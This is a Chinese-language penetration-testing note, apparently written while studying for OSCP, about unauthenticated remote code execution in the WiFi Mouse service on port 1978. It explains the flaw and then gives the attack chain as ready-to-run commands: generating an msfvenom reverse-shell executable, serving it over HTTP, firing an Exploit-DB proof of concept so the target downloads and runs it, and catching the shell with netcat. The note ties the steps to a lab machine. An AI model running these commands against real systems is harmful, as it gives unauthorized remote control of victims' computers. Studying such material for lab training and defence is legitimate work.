# 💥 WiFi Mouse 遠端代碼執行 (wifi-mouse-rce)

本文件說明 WiFi Mouse 服務（運作於 UDP/TCP 1978 Port）漏洞成因、檢測方法與遠端命令執行（RCE）利用技巧。

---

## 🔍 漏洞成因與原理

WiFi Mouse 是一款允許行動裝置遠端控制電腦滑鼠與鍵盤的應用程式。當伺服器端開啟並監聽於 1978 連接埠時，其通訊協定並未包含任何身分驗證機制，亦未對傳入的字元串或鍵盤輸入進行安全清理。

攻擊者只要向目標主機的 1978 連接埠發送特定格式的 Socket 封包（模擬鍵盤輸入或特定選單命令），即可直接在目標機上開啟命令提示字元 (cmd.exe) 並輸入任意 PowerShell 或外傳命令，下載並執行惡意載荷，從而達成無認證遠端代碼執行 (RCE)。

> [!NOTE]
> 預設服務開在 1978 Port，在 Windows 環境下常以當前登入使用者或特定服務帳號權限執行。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
使用連接埠掃描工具確認 1978 連接埠是否開放：
```bash
rustscan -a <TARGET_IP> -p 1978
```

### 2. 基本利用方法
1. **生成惡意 Reverse Shell 可執行檔**：
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=443 -f exe -o shell.exe
   ```
2. **架設 HTTP 伺服器供下載**：
   ```bash
   python3 -m http.server 8080
   ```
3. **利用 Exploit 腳本發送模擬鍵盤 Payload**：
   可以使用 Exploit-DB 現成 POC（如 49601.py / 50972.py）：
   ```bash
   python2 49601.py <TARGET_IP> <KALI_IP>:8080 shell.exe
   ```
4. **監聽並接收 Shell**：
   ```bash
   rlwrap nc -lvnp 443
   ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[OSCP-A]]（對 `192.168.x.145` 主機掃描發現 1978 Port 開啟，使用 WiFi Mouse RCE POC 發送載荷觸發 `shell.exe`，成功反彈接回 `oscp\offsec` 帳戶 Shell）。
